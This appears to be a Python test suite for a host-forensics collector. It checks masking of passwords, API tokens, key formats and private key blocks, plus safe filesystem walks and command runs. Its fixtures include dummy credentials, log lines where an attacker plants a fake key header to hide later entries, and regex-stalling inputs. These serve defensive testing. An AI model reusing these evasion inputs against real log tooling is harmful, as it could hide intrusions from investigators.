            b"sshpass -p S3cret ssh host": b"sshpass -p [MASKED:password] ssh host",
            b"curl -u admin:S3cret http://x": b"curl -u admin:[MASKED:password] http://x",
            b"wget --user=admin:S3cret http://x": b"wget --user=admin:[MASKED:password] http://x",
            b"redis-cli -a S3cret ping": b"redis-cli -a [MASKED:password] ping",
            b"openssl rsa -passin pass:S3cret -in k": (
                b"openssl rsa -passin pass:[MASKED:password] -in k"
            ),
            b"htpasswd -cb f user S3cret": b"htpasswd -cb f user [MASKED:password]",
            b"docker login -u u -p S3cret reg": b"docker login -u u -p [MASKED:password] reg",
            b"aws configure set aws_secret_access_key wJalrXUtnFEMIK7MDENG": (
                b"aws configure set aws_secret_access_key [MASKED:password]"
            ),
        }
        for line, expected in cases.items():
            self.assertEqual(self.mask(line + b"\n")[0], expected + b"\n", line)

    def test_ordinary_commands_and_log_lines_stay_whole(self):
        for line in (
            b"sshd[1]: Failed password for root from 192.0.2.9 port 22 ssh2\n",
            b"sshd[1]: Accepted password for jch from 192.0.2.9 port 22 ssh2\n",
            b"sudo -u postgres psql\n",
            b"ps -u root\n",
            b"useradd -u 1001 bob\n",
            b"curl -u admin http://x\n",
            b"htpasswd -c f user\n",
        ):
            self.assertEqual(self.mask(line), (line, {}), line)

    def test_failed_login_rules_stay_fast_on_hostile_lines(self):
        line = b"invalid user " * 50000 + b"\n"
        started = time.monotonic()
        self.mask(line)
        self.assertLess(time.monotonic() - started, SLOW)

    def test_each_rule(self):
        cases = [
            (b"export DB_PASSWORD=hunter2\n", b"hunter2", "password"),
            (b'{"api_key": "abc123"}\n', b"abc123", "password"),
            (b"db_pwd=x9\n", b"x9", "password"),
            (b"tool --token tok123 --x\n", b"tok123", "password"),
            (b"mysqldump -u root -pPw1 db\n", b"Pw1", "mysql_password"),
            (b"Authorization: Bearer abcdefghij\n", b"abcdefghij", "auth_header"),
            (b"curl -H 'X: Bearer zyxwvutsrq'\n", b"zyxwvutsrq", "bearer_token"),
            (b"git clone https://u:pw42@host/r\n", b"pw42", "url_password"),
            (b"key AKIAABCDEFGHIJKLMNOP\n", b"AKIAABCDEFGHIJKLMNOP", "aws_access_key"),
            (b"ghp_" + b"a" * 36 + b"\n", b"ghp_", "github_token"),
            (b"xoxb-123456789012-abc\n", b"xoxb-", "slack_token"),
            (b"sk_live_" + b"b" * 24 + b"\n", b"sk_live_", "stripe_key"),
            (b"sk-ant-api03-" + b"c" * 30 + b"\n", b"sk-ant-", "anthropic_key"),
            (b"eyJhbGciOiJI.eyJzdWIiOiIx.c2lnbmF0dXJl\n", b"eyJ", "jwt"),
        ]
        for text, secret, kind in cases:
            masked, counts = self.mask(text)
            self.assertNotIn(secret, masked, text)
            self.assertIn(b"[MASKED:" + kind.encode() + b"]", masked, text)
            self.assertEqual(counts, {kind: 1}, text)

    def test_private_key_blocks_across_lines(self):
        text = (
            b"before\n-----BEGIN RSA PRIVATE KEY-----\nMIIEow\nAAAA\n"
            b"-----END RSA PRIVATE KEY-----\nafter\n"
        )
        masked, counts = self.mask(text)
        self.assertEqual(masked, b"before\n[MASKED:private_key]\nafter\n")
        self.assertEqual(counts, {"private_key": 1})

    def test_fake_key_start_cannot_hide_later_lines(self):
        text = (
            b"Oct 26 10:00:00 web01 attacker: -----BEGIN RSA PRIVATE KEY-----\n"
            b"Oct 26 10:00:05 web01 sshd[9]: Accepted password for root from 198.51.100.7\n"
            b"Oct 26 10:00:06 web01 sudo[10]: root : COMMAND=/bin/sh\n"
        )
        masked, counts = self.mask(text)
        self.assertEqual(
            masked,
            b"Oct 26 10:00:00 web01 attacker: [MASKED:private_key]\n" + text.split(b"\n", 1)[1],
        )
        self.assertEqual(counts, {"private_key": 1, "private_key_unterminated": 1})

    def test_key_block_cannot_run_on_forever(self):
        text = b"-----BEGIN RSA PRIVATE KEY-----\n" + b"QUFBQUFB\n" * 300 + b"visible line\n"
        masked, counts = self.mask(text)
        self.assertEqual(masked, b"[MASKED:private_key]\n" + b"QUFBQUFB\n" * 44 + b"visible line\n")
        self.assertEqual(counts["private_key_unterminated"], 1)

    def test_encrypted_key_with_headers_is_masked_whole(self):
        text = (
            b"-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\n"
            b"DEK-Info: AES-128-CBC,0123456789ABCDEF\n\nMIIEow==\n"
            b"-----END RSA PRIVATE KEY-----\nafter\n"
        )
        masked, counts = self.mask(text)
        self.assertEqual(masked, b"[MASKED:private_key]\nafter\n")
        self.assertEqual(counts, {"private_key": 1})

    def test_key_logged_line_by_line_keeps_the_log_prefix(self):
        text = (
            b"Oct 26 app[1]: -----BEGIN PRIVATE KEY-----\n"
            b"Oct 26 app[1]: MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n"
            b"Oct 26 app[1]: -----END PRIVATE KEY-----\n"
        )
        masked, _ = self.mask(text)
        self.assertEqual(
            masked,
            b"Oct 26 app[1]: [MASKED:private_key]\nOct 26 app[1]: [MASKED:private_key]\n"
            b"Oct 26 app[1]: \n",
        )

    def test_fake_key_start_cannot_hide_assignments(self):
        # "=" counts as base64 only as padding at the end.
        for line in (b"COMMAND=/bin/bash\n", b"sudo[10]: root : COMMAND=/bin/bash\n"):
            masked, counts = self.mask(b"-----BEGIN RSA PRIVATE KEY-----\n" + line)
            self.assertEqual(masked, b"[MASKED:private_key]\n" + line, line)
            self.assertEqual(counts["private_key_unterminated"], 1)

    def test_short_last_line_of_a_logged_key_is_masked(self):
        text = (
            b"Oct 26 app[1]: -----BEGIN PRIVATE KEY-----\n"
            b"Oct 26 app[1]: MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n"
            b"Oct 26 app[1]: AQI=\n"
            b"Oct 26 app[1]: -----END PRIVATE KEY-----\n"
        )
        masked, counts = self.mask(text)
        self.assertNotIn(b"AQI=", masked)
        self.assertEqual(counts, {"private_key": 1})

    def test_other_programs_lines_end_a_logged_key(self):
        text = b"Oct 26 app[1]: -----BEGIN PRIVATE KEY-----\nOct 26 other[2]: QUFBQUFB\n"
        masked, counts = self.mask(text)
        self.assertEqual(
            masked, b"Oct 26 app[1]: [MASKED:private_key]\nOct 26 other[2]: QUFBQUFB\n"
        )
        self.assertEqual(counts["private_key_unterminated"], 1)

    def test_kept_log_prefix_is_masked_too(self):
        text = (
            b"app[1]: -----BEGIN PRIVATE KEY-----\n"
            b"password=hunter2 app[1]: MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n"
        )
        masked, counts = self.mask(text)
        self.assertEqual(
            masked,
            b"app[1]: [MASKED:private_key]\n"
            b"password=[MASKED:password] app[1]: [MASKED:private_key]\n",
        )
        self.assertEqual(counts["password"], 1)

    def test_sudo_tags_and_pam_flags_are_kept(self):
        # Evidence the sudo and PAM checks compare; none of it can be a secret.
        for line in (
            b"%wheel\tALL=(ALL)\tNOPASSWD: ALL\n",
            b"scanner ALL=(root) NOPASSWD: /usr/bin/python3 -I -B -\n",
            b"deploy ALL=(root) PASSWD: /usr/bin/systemctl\n",
            b"account [success=ok new_authtok_reqd=ok user_unknown=bad default=die] pam_sss.so\n",
            b"auth [success=done authinfo_unavail=ignore auth_err=die default=bad] pam_sss.so\n",
            b"auth [success=2 default=ignore] pam_unix.so\n",
            b"auth required pam_debug.so auth=authinfo_unavail cred=success\n",
        ):
            masked, counts = self.mask(line)
            self.assertEqual((masked, counts), (line, {}), line)

    def test_sudo_tags_are_kept_only_in_sudo_rules(self):
        for kept in (
            b"jch ALL = (root) NOPASSWD:SETENV: /bin/a, PASSWD: /bin/b\n",
            b"#1000 ALL=(ALL) NOPASSWD: ALL\n",
            b"%#27 ALL=(ALL) NOPASSWD: ALL\n",
            b"%:admins ALL = NOPASSWD: ALL\n",
            b"jch 10.0.0.0/8 = (root) NOPASSWD: ALL\n",
        ):
            self.assertEqual(self.mask(kept), (kept, {}), kept)
        for line in (
            b"root ALL=(ALL) ALL # note=PASSWD: hunter2\n",  # in the comment
            b"root ALL=(ALL) /bin/run --x=PASSWD: hunter2\n",  # in the command
            b"app: PASSWD: hunter2\n",
            b"Oct 26 10:00:00 web01 app[7]: NOPASSWD: hunter2\n",
            b"user=bob PASSWD: hunter2\n",
            b"# %wheel ALL=(ALL) NOPASSWD: hunter2\n",
        ):
            masked, counts = self.mask(line)
            self.assertNotIn(b"hunter2", masked, line)
            self.assertEqual(counts, {"password": 1}, line)

    def test_secrets_near_the_exceptions_are_still_masked(self):
        cases = {
            b"auth required pam_debug.so auth=success/S3cret\n": 1,
            b"auth [auth_err=die:S3cret default=bad] pam_sss.so\n": 1,
            b"session optional pam_exec.so /x password=hunter2\n": 1,
            b"auth_err=hunter2 auth=letmein\n": 2,
            b"NOPASSWD=secret passwd: hunter2\n": 2,
            b"new_authtok_reqd=okay2 auth_err=dieXYZ\n": 2,
        }
        for line, hits in cases.items():
            masked, counts = self.mask(line)
            self.assertEqual(counts, {"password": hits}, line)
            for secret in (b"hunter2", b"letmein", b"secret", b"okay2", b"dieXYZ", b"S3cret"):
                self.assertNotIn(secret, masked, line)

    def test_password_hashes_are_masked_anywhere(self):
        hashes = (
            b"$1$abcdefgh$" + b"w" * 22,
            b"$2b$12$" + b"a" * 53,
            b"$5$rounds=5000$saltsaltsalt$" + b"z" * 43,
            b"$6$saltsalt$" + b"x" * 86,
            b"$7$CU..../....saltsalt$" + b"s" * 43,
            b"$y$j9T$abcdefghijklmnop$" + b"Q" * 43,
            b"$gy$j9T$abcdefghijklmnop$" + b"Q" * 43,
            # Unusual but valid: empty and non-base64 salts, a long scrypt salt.
            b"$6$$" + b"x" * 86,
            b"$6$a-b_c$" + b"x" * 86,
            b"$1$a_b$" + b"w" * 22,
            b"$y$j9T$$" + b"Q" * 43,
            b"$md5$$$" + b"m" * 22,
            b"$7$CU..../...." + b"s" * 86 + b"$" + b"h" * 43,
        )
        for value in hashes:
            for line in (
                b"copied:" + value + b":20000:0:99999:7:::\n",
                b"locked:!" + value + b":20000::\n",
                b"note " + value + b" end\n",
            ):
                masked, counts = self.mask(line)
                self.assertNotIn(value[-16:], masked, line)
                self.assertEqual(counts, {"password_hash": 1}, line)

    def test_hash_inside_a_credential_keeps_the_whole_value_masked(self):
        masked, _ = self.mask(b"password=$6$saltsalt$" + b"x" * 86 + b"!PlainTail\n")
        self.assertEqual(masked, b"password=[MASKED:password]\n")

    def test_hash_attached_to_an_option_is_masked(self):
        line = b"COMMAND=/usr/sbin/usermod -p$6$saltsalt$" + b"x" * 86 + b" alice\n"
        masked, counts = self.mask(line)
        self.assertEqual(masked, b"COMMAND=/usr/sbin/usermod -p[MASKED:password_hash] alice\n")
        self.assertEqual(counts, {"password_hash": 1})

    def test_hostile_hash_fragments_mask_in_linear_time(self):
        # A 1 MiB line of almost-hashes must not stall the collector (limits
        # are checked between lines). The old pattern took ~0.8 s on 28 KiB.
        for fragment in (
            b",$6$abc",
            b"$y$j9T$",
            b"$2b$12$",
            b"$7$abc$",
            b"$md5,rounds=1$",
            b"$1$$",
        ):
            line = fragment * (1024 * 1024 // len(fragment)) + b"\n"
            started = time.monotonic()
            self.mask(line)
            self.assertLess(time.monotonic() - started, SLOW, fragment)

    def test_dollar_text_that_is_not_a_hash_is_kept(self):
        for line in (b"price is $1$ and $6$ total\n", b"PS1='\\$ ' $HOME/$USER\n"):
            self.assertEqual(self.mask(line), (line, {}), line)

    def test_quoted_values_are_masked_whole(self):
        for text in (
            b'password="first second" x\n',
            b"tool --password 'first second' y\n",
            b'secret: "with \\" escaped quote" z\n',
        ):
            masked, counts = self.mask(text)
            self.assertNotIn(b"first", masked, text)
            self.assertNotIn(b"second", masked, text)
            self.assertNotIn(b"escaped", masked, text)
            self.assertEqual(counts, {"password": 1}, text)

    def test_quoted_mysql_passwords_are_masked_whole(self):
        cases = [
            (
                b"mysql -u root -p'first second' db\n",
                b"mysql -u root -p[MASKED:mysql_password] db\n",
            ),
            (b'mysqldump -p"a b" x\n', b"mysqldump -p[MASKED:mysql_password] x\n"),
        ]
        for text, expected in cases:
            self.assertEqual(self.mask(text), (expected, {"mysql_password": 1}), text)

    def test_secrets_beside_a_key_block_are_masked(self):
        masked, counts = self.mask(
            b"token=hunter2 -----BEGIN PRIVATE KEY-----\nMII\n"
            b"-----END PRIVATE KEY----- password=zz9\n"
        )
        self.assertNotIn(b"hunter2", masked)
        self.assertNotIn(b"zz9", masked)
        self.assertNotIn(b"MII", masked)
        self.assertEqual(counts, {"private_key": 1, "password": 2})

    def test_masked_values_are_not_masked_twice(self):
        masked, counts = self.mask(b"token=ghp_" + b"d" * 36 + b"\n")
        self.assertEqual(masked, b"token=[MASKED:github_token]\n")
        self.assertEqual(counts, {"github_token": 1})


class ReadSmallTests(unittest.TestCase):
    def test_read_errors_after_opening_count_as_missing(self):
        collector = load_collector("/")

        class Failing(io.BytesIO):
            def read(self, *args):
                raise OSError(5, "Input/output error")

        collector.open_regular_file = lambda absolute: (Failing(), None)
        self.assertIsNone(collector.read_small("/etc/os-release"))
        self.assertEqual(collector.read_os_release(), {})


class PriorityTests(unittest.TestCase):
    def test_collector_lowers_its_own_priority(self):
        settings_json = settings([])
        program = COLLECTOR.read_text() + "\nmain(" + json.dumps(settings_json) + ")\n"
        result = subprocess.run(
            [sys.executable, "-I", "-B", "-"],
            input=program.encode("utf-8"),
            capture_output=True,
            timeout=60,
        )
        manifest = json.loads(gzip.decompress(result.stdout).splitlines()[0])
        self.assertEqual(manifest["priority"]["nice"], 19)
        self.assertIn(manifest["priority"]["io"], ("idle", "unchanged"))
        if os.uname().machine == "x86_64":
            self.assertEqual(manifest["priority"]["io"], "idle")
        self.assertEqual(manifest["masking_version"], 8)


# --- PR 1.1 groundwork: walks, commands, the journal, resource use ------------------


def direct_run(collector, seconds=60, source_bytes=1 << 20):
    """A Run outside main(), for calling helpers directly. Returns (run, read),
    where read() closes the stream and returns its records."""
    out = io.BytesIO()
    stream = collector.Stream(out)
    run = collector.Run(
        stream, json.loads(settings([], source_bytes=source_bytes)), time.monotonic() + seconds
    )

    def read():
        stream.close()
        return [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]

    return run, read


FAKE_JOURNALCTL = b"""#!/bin/sh
printf '{"MESSAGE":"args %s"}\\n' "$*"
printf '{"MESSAGE":"sudo: COMMAND=/usr/bin/mysql -pS3cret"}\\n'
echo 'warning: token=abc123def' >&2
exit 0
"""


class WalkTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.collector = load_collector(self.root)
        self.write("etc/app/conf", b"setting = 1\n")
        tool = self.write("etc/app/bin/tool", b"#!/bin/sh\necho hi\n")
        tool.chmod(0o4755)
        big = self.write("etc/app/bin/big", b"x" * 4096)
        big.chmod(0o755)
        self.write("etc/app/deep/a/b/c/file", b"deep\n")
        os.symlink("/etc/shadow", Path(self.root, "etc/app/shadow-link"))
        os.symlink("/", Path(self.root, "etc/app/root-link"))

    def walk(self, **kwargs):
        run, _ = direct_run(self.collector)
        walk = self.collector.Walk(run, "/etc/app", **kwargs)
        return {entry["path"]: entry for entry in walk}, walk.summary()

    def test_records_entries_and_hashes_small_executables(self):
        entries, summary = self.walk(hash_bytes=1024)
        self.assertEqual(entries["/etc/app"]["type"], "d")
        tool = entries["/etc/app/bin/tool"]
        self.assertEqual(tool["mode"], "4755")
        expected = hashlib.sha256(b"#!/bin/sh\necho hi\n").hexdigest()
        self.assertEqual(tool["sha256"], expected)
        self.assertNotIn("sha256", entries["/etc/app/conf"])  # not executable
        self.assertEqual(entries["/etc/app/bin/big"]["hash_skipped"], "larger than 1024 bytes")
        self.assertIn("/etc/app/deep/a/b/c/file", entries)
        self.assertFalse(summary["truncated"])
        self.assertEqual(summary["entries"], len(entries))

    def test_hash_all_files(self):
        entries, _ = self.walk(hash_files="all")
        self.assertIn("sha256", entries["/etc/app/conf"])

    def test_never_follows_links(self):
        entries, _ = self.walk()
        self.assertEqual(entries["/etc/app/shadow-link"]["type"], "l")
        self.assertEqual(entries["/etc/app/shadow-link"]["link_target"], "/etc/shadow")
        self.assertEqual(entries["/etc/app/root-link"]["link_target"], "/")
        self.assertFalse(any(p.startswith("/etc/app/root-link/") for p in entries))

    @contextlib.contextmanager
    def on_disks(self, collector, disks):
        """The folders in `disks`, and all in them, as if on other disks: {folder: device}."""

        def on_its_disk(name, info):
            within = [d for d in disks if name == d or name.startswith(d + "/")]
            values = list(info)
            values[2] = disks[max(within, key=len)] if within else 0
            return os.stat_result(values)

        real_scandir, real_open, opened = os.scandir, collector._open_directory, {}
        real_fstat = os.fstat

        class Item:
            def __init__(self, item, folder):
                self.item, self.name, self.folder = item, item.name, folder

            def stat(self, follow_symlinks=True):
                info = self.item.stat(follow_symlinks=follow_symlinks)
                return on_its_disk(self.folder + "/" + self.name, info)

        def open_directory(name):
            fd = real_open(name)
            opened[fd] = name
            return fd

        @contextlib.contextmanager
        def scandir(folder):
            with real_scandir(folder) as listing:
                if folder in opened:
                    yield (Item(item, opened[folder]) for item in listing)
                else:
                    yield listing

        def fstat(fd):
            return on_its_disk(opened[fd], real_fstat(fd)) if fd in opened else real_fstat(fd)

        def lstat(name, **more):
            return on_its_disk("", real_lstat(name, **more))

        real_lstat = os.lstat
        fake = unittest.mock.patch.object
        with (
            fake(collector, "_open_directory", open_directory),
            fake(collector.os, "scandir", scandir),
            fake(collector.os, "fstat", fstat),
            fake(collector.os, "lstat", lstat),
        ):
            yield

    def mounts(self, *points):
        lines = ["22 1 8:1 / / rw - ext4 none rw\n"]
        lines += [
            f"{n} 22 8:{n} / {point} rw - {fstype} none rw\n"
            for n, (point, fstype) in enumerate(points, 30)
        ]
        self.write(OWN_MOUNTS, "".join(lines).encode())

    def test_only_the_named_mount_is_entered_and_none_inside_it(self):
        self.mounts(("/etc/app/deep", "vfat"))
        collector = load_collector(self.root)
        disks = {"/etc/app/bin": 1, "/etc/app/deep": 2, "/etc/app/deep/a/b": 3}

        def walked(enter):
            run, _ = direct_run(collector)
            walk = collector.Walk(run, "/etc/app", enter=enter)
            with self.on_disks(collector, disks):
                return {e["path"] for e in walk}, walk.summary()

        found, summary = walked(("/etc/app/deep",))
        self.assertIn("/etc/app/deep/a", found)
        self.assertIn("/etc/app/deep/a/b", found)  # the entry, on the entered disk's folder
        self.assertNotIn("/etc/app/deep/a/b/c", found)
        self.assertNotIn("/etc/app/bin/tool", found)
        self.assertEqual((summary["entered"], summary["not_descended"]["other_filesystem"]), (1, 2))
        found, summary = walked(())
        self.assertNotIn("/etc/app/deep/a", found)
        self.assertNotIn("entered", summary)
        self.assertEqual(summary["not_descended"]["other_filesystem"], 2)

    def test_a_btrfs_subvolume_is_searched_as_it_is_no_mount(self):
        """It has a device number of its own, but it isn't in the table of mounts."""
        collector = load_collector(self.root)
        disks = {"/etc/app/deep": 2, "/home/amy/sub": 3}
        self.write("home/amy/sub/x", b"x")
        inside = os.stat(Path(self.root, "etc/app/deep")).st_ino

        def walked(top, number):
            """`number`: the mount the kernel says /etc/app/deep is in; the rest are in 30."""
            collector._mount_id = lambda fd: number if os.fstat(fd).st_ino == inside else "30"
            run, _ = direct_run(collector)
            walk = collector.Walk(run, top)
            with self.on_disks(collector, disks):
                return {e["path"] for e in walk}, walk.summary()["left_mounts"]

        found, left = walked("/etc/app", "30")
        self.assertIn("/etc/app/deep/a", found)
        self.assertEqual(left, [])
        for number in ("31", None):  # a mount; the kernel doesn't say
            found, left = walked("/etc/app", number)
            self.assertNotIn("/etc/app/deep/a", found)
            self.assertEqual(left, ["/etc/app/deep"])
        # Only in the system's own places: elsewhere they can be many, and large.
        self.assertEqual(walked("/home/amy", "30")[1], ["/home/amy/sub"])
        real = load_collector(self.root)
        self.write(f"proc/{os.getpid()}/fdinfo/7", b"pos:\t0\nflags:\t0\nmnt_id:\t29\nino:\t4\n")
        self.assertEqual((real._mount_id(7), real._mount_id(8)), ("29", None))

    def test_a_program_on_the_boot_disk_is_reported(self):
        self.write("boot/efi/x", b"\x7fELF").chmod(0o4755)
        for points, entered in (
            ([("/boot/efi", "vfat")], 1),
            ([("/boot/efi", "ext4")], 1),
            ([("/boot/efi", "fuse.x")], 0),  # it could hang: left out, and a gap
            ([("/boot/efi", "vfat"), ("/boot/efi", "fuse.x")], 0),  # the one on top
            ([], 0),  # not in the table: mounted since it was read
        ):
            self.mounts(*points)
            collector = load_collector(self.root)
            collector.file_capabilities = lambda absolute: ({}, None)
            with self.on_disks(collector, {"/boot/efi": 5}):
                records = collect(self.root, ["system_files"], collector=collector)
            found = [r["path"] for r in records_named(records, "privileged_file")]
            [boot] = [w for w in records_named(records, "walk_summary") if w["top"] == "/boot"]
            self.assertEqual("/boot/efi/x" in found, bool(entered), points)
            self.assertEqual(boot["entered"], entered)
            self.assertEqual(boot["not_descended"]["other_filesystem"], 1 - entered)

    def test_what_could_not_be_looked_at_is_counted_and_what_is_gone_is_not(self):
        collector = load_collector(self.root)
        run, _ = direct_run(collector)

        def unseen(field="unseen", **patches):
            walk = collector.Walk(run, "/etc/app")
            kept = {name: getattr(collector, name) for name in patches}
            vars(collector).update(patches)
            try:
                list(walk)
            finally:
                vars(collector).update(kept)
            return walk.summary()[field]

        real_open = collector._open_directory

        def refusing(error):
            def opened(name):
                if name == "/etc/app/deep/a":
                    raise error
                return real_open(name)

            return opened

        self.assertEqual(unseen(), 0)
        self.assertEqual(unseen(_open_directory=refusing(PermissionError(13, "no"))), 1)
        self.assertEqual(unseen(_open_directory=refusing(FileNotFoundError(2, "gone"))), 0)
        network = lambda name: "network_filesystem" if name == "/etc/app/deep" else None  # noqa: E731
        self.assertEqual(unseen(mount_risk=network), 1)
        self.assertEqual(unseen(mount_risk=network, field="unseen_mounts"), 1)
        self.assertEqual(unseen(field="unseen_mounts"), 0)
        self.assertEqual(unseen(mount_risk=network, field="left_mounts"), ["/etc/app/deep"])
        refused = refusing(PermissionError(13, "no"))
        self.assertEqual(unseen(_open_directory=refused, field="unseen_mounts"), 0)

    def test_the_boot_disk_is_searched(self):
        self.write("boot/efi/x", b"x")
        records = collect(self.root, ["system_files"])
        [boot] = [w for w in records_named(records, "walk_summary") if w["top"] == "/boot"]
        self.assertEqual(boot["entered"], 0)  # no disk of its own here
        self.assertEqual(load_collector(self.root).BOOT_DISK, "/boot/efi")

    def test_depth_limit_is_a_recorded_gap(self):
        entries, summary = self.walk(max_depth=2)
        self.assertEqual(entries["/etc/app/deep/a"]["not_descended"], "depth")
        self.assertNotIn("/etc/app/deep/a/b", entries)
        self.assertEqual(summary["not_descended"]["depth"], 1)

    def test_depth_zero_lists_only_the_top(self):
        entries, summary = self.walk(max_depth=0)
        self.assertEqual(list(entries), ["/etc/app"])
        self.assertEqual(entries["/etc/app"]["not_descended"], "depth")
        self.assertFalse(summary["truncated"])

    def test_entry_limit_checked_before_opening_a_directory(self):
        entries, summary = self.walk(max_entries=1)
        self.assertEqual(list(entries), ["/etc/app"])
        self.assertEqual(summary["truncated_reason"], "entries")

    def test_entry_limit_truncates(self):
        entries, summary = self.walk(max_entries=3)
        self.assertEqual(len(entries), 3)
        self.assertEqual(summary["truncated_reason"], "entries")

    def test_out_of_time_stops_the_walk(self):
        run, _ = direct_run(self.collector, seconds=-1)
        walk = self.collector.Walk(run, "/etc/app")
        self.assertEqual(len(list(walk)), 1)  # the top only
        self.assertEqual(walk.summary()["truncated_reason"], "time")

    def test_top_link_records_its_target(self):
        os.symlink("/etc/app", Path(self.root, "etc/app-link"))
        run, _ = direct_run(self.collector)
        entries = list(self.collector.Walk(run, "/etc/app-link"))
        self.assertEqual(len(entries), 1)
        self.assertEqual(entries[0]["link_target"], "/etc/app")

    def test_parent_swapped_for_a_link_is_not_followed(self):
        os.makedirs(Path(self.root, "elsewhere/a/secret-dir"))
        run, _ = direct_run(self.collector)
        seen = []
        for entry in self.collector.Walk(run, "/etc/app"):
            seen.append(entry)
            if entry.get("path") == "/etc/app/deep/a" and "error" not in entry:
                # /etc/app/deep/a is queued; now make its parent a link elsewhere.
                os.rename(Path(self.root, "etc/app/deep"), Path(self.root, "etc/app/deep-old"))
                os.symlink(Path(self.root, "elsewhere"), Path(self.root, "etc/app/deep"))
        paths = [e["path"] for e in seen]
        self.assertNotIn("/etc/app/deep/a/secret-dir", paths)
        self.assertIn({"path": "/etc/app/deep/a", "error": "replaced during the walk"}, seen)

    def test_missing_top_is_an_error_entry(self):
        run, _ = direct_run(self.collector)
        walk = self.collector.Walk(run, "/nowhere")
        self.assertIn("error", list(walk)[0])
        self.assertEqual(walk.summary()["errors"], 1)

    def test_walking_changes_no_access_times(self):
        conf = Path(self.root, "etc/app/conf")
        before = conf.stat().st_atime_ns
        self.walk(hash_files="all")
        self.assertEqual(conf.stat().st_atime_ns, before)


class CommandTests(FixtureRoot):
    def install(self, script, mode=0o755):
        target = self.write("usr/bin/journalctl", script)
        target.chmod(mode)
        return target

    def run_command(self, args=("--x",), seconds=60, source_bytes=1 << 20, transform=None):
        collector = load_collector(self.root)
        run, read = direct_run(collector, seconds=seconds, source_bytes=source_bytes)
        timed_out = False
        self.failure = None
        try:
            code = collector.run_command(run, "test", "journalctl", list(args), transform)
        except collector.ModuleTimeout:
            code, timed_out = None, True
        except collector.CommandFailed as exc:
            code, self.failure = None, str(exc)
        return code, timed_out, read()

    def test_output_is_a_masked_command_source(self):
        self.install(FAKE_JOURNALCTL)
        code, _, records = self.run_command(args=["--a", "b c"])
        self.assertEqual(code, 0)
        ((name, (start, content, end)),) = sources(records).items()
        self.assertEqual(start["kind"], "command")
        self.assertEqual(start["meta"]["argv"], ["/usr/bin/journalctl", "--a", "b c"])
        self.assertEqual(name, "/usr/bin/journalctl --a 'b c'")
        expected = hashlib.sha256(FAKE_JOURNALCTL).hexdigest()
        self.assertEqual(start["meta"]["executable_sha256"], expected)
        self.assertIn(b'"args --a b c"', content)
        self.assertNotIn(b"S3cret", content)
        self.assertEqual(end["exit_code"], 0)
        self.assertEqual(end["stderr"], "warning: token=[MASKED:password]\n")
        self.assertEqual(end["masked"], {"mysql_password": 1, "password": 1})

    def test_gets_no_input_and_a_fixed_environment(self):
        self.install(b"#!/bin/sh\nread x && echo got-input\nenv | sort\n")
        _, _, records = self.run_command()
        ((_, content, _),) = sources(records).values()
        self.assertNotIn(b"got-input", content)
        names = {line.split("=")[0] for line in content.decode().split()}
        # The shell adds PWD, SHLVL and _ itself.
        self.assertEqual(names - {"PWD", "SHLVL", "_"}, {"LC_ALL", "PATH"})
        self.assertIn("PATH=/usr/sbin:/usr/bin:/sbin:/bin", content.decode())

    def test_input_is_opened_read_only(self):
        # Access mode 0 (O_RDONLY) in the low bits of the flags of stdin.
        self.install(b"#!/bin/sh\nexec grep '^flags' /proc/self/fdinfo/0\n")
        _, _, records = self.run_command()
        ((_, content, _),) = sources(records).values()
        self.assertEqual(int(content.split()[1], 8) & 3, 0)

    def test_failure_ends_the_source_then_fails_the_module(self):
        self.install(b"#!/bin/sh\necho 'no journal files' >&2\nexit 3\n")
        _, _, records = self.run_command()
        self.assertEqual(self.failure, "journalctl exited with status 3")
        ((_, _, end),) = sources(records).values()
        self.assertEqual((end["exit_code"], end["stderr"]), (3, "no journal files\n"))

    def test_failed_command_marks_the_module_and_run(self):
        self.install(b"#!/bin/sh\nexit 3\n")
        trailer = collect(self.root, ["auth_journal"])[-1]
        self.assertEqual(trailer["modules"]["auth_journal"]["status"], "error")
        self.assertEqual(trailer["status"], "partial")

    def test_long_error_output_withholds_the_cut_line(self):
        # 4,000 bytes of filler, so the 4 KiB cap falls inside a URL password.
        filler = b"line of forty characters, padding....."
        script = b"#!/bin/sh\nfor i in $(seq 1 100); do echo '%s' >&2; done\n" % filler
        script += b"echo 'url https://u:hunter2-very-long-password@example.com' >&2\n" * 10
        self.install(script)
        _, _, records = self.run_command()
        ((_, _, end),) = sources(records).values()
        self.assertTrue(end["stderr_truncated"])
        self.assertTrue(end["stderr"].endswith("\n"))
        self.assertLessEqual(len(end["stderr"]), 4096)
        self.assertNotIn("hunter2", end["stderr"])

    def test_error_line_cut_by_a_kill_is_withheld(self):
        self.install(b"#!/bin/sh\nprintf 'ok\\nurl https://u:hunter2-partial' >&2\nexec sleep 30\n")
        _, timed_out, records = self.run_command(seconds=1)
        self.assertTrue(timed_out)
        ((_, _, end),) = sources(records).values()
        self.assertEqual(end["stderr"], "ok\n")
        self.assertTrue(end["stderr_truncated"])

    def test_output_line_cut_by_the_deadline_is_withheld(self):
        self.install(b"#!/bin/sh\nprintf 'ok\\nurl https://u:hunter2-partial'\nexec sleep 30\n")
        _, timed_out, records = self.run_command(seconds=1)
        self.assertTrue(timed_out)
        ((_, content, end),) = sources(records).values()
        self.assertEqual(content, b"ok\n")
        self.assertEqual(end["truncated_reason"], "time")

    def test_endless_line_stops_at_the_byte_cap(self):
        self.install(b"#!/bin/sh\nexec head -c 5000000 /dev/zero\n")
        began = time.monotonic()
        _, timed_out, records = self.run_command(source_bytes=1 << 20, seconds=30)
        self.assertLess(time.monotonic() - began, 10)
        self.assertFalse(timed_out)
        ((_, content, end),) = sources(records).values()
        self.assertEqual((content, end["truncated_reason"]), (b"", "size"))

    def test_child_holding_the_pipes_is_killed_at_the_deadline(self):
        # The command exits at once, leaving a child with its output open.
        self.install(b"#!/bin/sh\nsleep 30 &\necho done\n")
        began = time.monotonic()
        _, timed_out, records = self.run_command(seconds=1)
        self.assertLess(time.monotonic() - began, 10)
        self.assertTrue(timed_out)
        ((_, content, _),) = sources(records).values()
        self.assertEqual(content, b"done\n")

    def test_size_cap_stops_the_command(self):
        self.install(b"#!/bin/sh\nwhile :; do echo 0123456789; done\n")
        code, timed_out, records = self.run_command(source_bytes=1000)
        self.assertFalse(timed_out)
        self.assertLess(code, 0)  # killed
        ((_, content, end),) = sources(records).values()
